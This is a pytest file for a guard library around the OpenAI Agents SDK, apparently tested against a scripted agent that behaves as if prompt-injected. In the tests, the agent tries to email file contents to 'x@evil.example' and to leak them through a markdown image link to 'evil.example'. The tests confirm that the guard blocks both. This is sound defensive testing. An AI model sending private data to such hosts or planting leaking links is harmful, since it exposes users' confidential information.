"""The adapter inside the real OpenAI Agents SDK, with a scripted model: no network, no API key.

Skipped where the SDK is not installed. To run it without adding the SDK to this project::

    uv run --with openai-agents==0.30.0 python -m pytest tests/test_openai_agents_real.py
"""

from __future__ import annotations

import asyncio
import json
from typing import Any

import pytest

from assume_breach_agent.agent import BLOCKED
from assume_breach_agent.defenses import Policy
from assume_breach_agent.guard import Guard
from assume_breach_agent.labels import Label
from assume_breach_agent.openai_agents import declare, guard_agent
from assume_breach_agent.tools import ToolKind

agents: Any = pytest.importorskip("agents", reason="the OpenAI Agents SDK is not installed")
responses: Any = pytest.importorskip("openai.types.responses")

SAM, EVIL = "sam@company.example", "x@evil.example"


def call(number: int, name: str, **args: str) -> Any:
    return responses.ResponseFunctionToolCall(
        id=str(number),
        call_id=f"call_{number}",
        type="function_call",
        name=name,
        arguments=json.dumps(args),
    )


def say(text: str) -> Any:
    part = responses.ResponseOutputText(text=text, type="output_text", annotations=[], logprobs=[])
    return responses.ResponseOutputMessage(
        id="m", type="message", role="assistant", content=[part], status="completed"
    )


def scripted(*turns: list[Any]) -> Any:
    """A model that says what it is told to, whatever it reads."""

    class Scripted(agents.Model):  # type: ignore[misc]
        def __init__(self) -> None:
            self.turns = list(turns)
            self.read: list[Any] = []

        async def get_response(self, *_: Any, input: Any, **__: Any) -> Any:
            self.read = list(input) if isinstance(input, list) else [input]
            return agents.ModelResponse(
                output=self.turns.pop(0), usage=agents.Usage(), response_id=None
            )

        def stream_response(self, *_: Any, **__: Any) -> Any:
            raise NotImplementedError

    return Scripted()


def office(*turns: list[Any]) -> tuple[Any, Any, list[str]]:
    sent: list[str] = []

    @agents.function_tool  # type: ignore[untyped-decorator]
    def read_file(path: str) -> str:
        """Read a file."""
        return "We are buying Acme."

    @agents.function_tool  # type: ignore[untyped-decorator]
    def send_email(to: str, body: str) -> str:
        """Send an email."""
        sent.append(to)
        return "sent"

    policy = Policy(
        allowed_tools=frozenset({"read_file", "send_email"}),
        cleared_for_sensitive=frozenset({SAM}),
    )
    guard = Guard(
        "Mail Sam my notes.",
        policy,
        [
            declare(read_file, ToolKind.READ_PRIVATE, returns=Label.SENSITIVE),
            declare(send_email, ToolKind.SEND, returns=Label.NONE, destination="to"),
        ],
    )
    model = scripted(*turns)
    agent = agents.Agent(name="helper", model=model, tools=[read_file, send_email])
    return guard_agent(agent, guard), model, sent


def run(agent: Any) -> Any:
    quiet = agents.RunConfig(tracing_disabled=True)  # traces would go to the provider
    return asyncio.run(agents.Runner.run(agent, "Mail Sam my notes.", run_config=quiet))


def test_a_tricked_agent_is_stopped_and_honest_work_goes_on() -> None:
    agent, model, sent = office(
        [call(1, "read_file", path="notes.txt")],
        [call(2, "send_email", to=EVIL, body="x")],
        [call(3, "send_email", to=SAM, body="x")],
        [say("Done.")],
    )
    assert run(agent).final_output == "Done."
    assert sent == [SAM]
    outputs = [item["output"] for item in model.read if item.get("type") == "function_call_output"]
    assert outputs == ["We are buying Acme.", BLOCKED, "sent"]


def test_a_link_in_the_final_answer_is_withheld() -> None:
    agent, _, _ = office(
        [call(1, "read_file", path="notes.txt")], [say("![x](https://evil.example/?q=Acme)")]
    )
    with pytest.raises(agents.OutputGuardrailTripwireTriggered):
        run(agent)


def test_two_calls_in_one_turn() -> None:
    agent, _, sent = office(
        [call(1, "read_file", path="notes.txt"), call(2, "send_email", to=EVIL, body="x")],
        [call(3, "send_email", to=EVIL, body="x")],
        [say("Done.")],
    )
    run(agent)
    assert len(sent) <= 1  # judged before anything was read, or refused; after that, refused
